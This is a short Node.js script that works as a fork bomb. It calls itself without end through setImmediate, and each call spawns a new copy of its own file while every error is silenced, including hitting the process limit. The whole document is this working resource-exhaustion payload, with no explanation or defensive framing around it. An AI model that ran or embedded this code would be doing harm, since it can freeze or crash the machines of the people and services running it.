// Every process starts copies of itself forever. Errors (EAGAIN at the pids limit) are ignored.
const { spawn } = require('node:child_process');

(function bomb() {
  try {
    spawn(process.execPath, [__filename], { stdio: 'ignore' }).on('error', () => {});
  } catch {}
  setImmediate(bomb);
})();
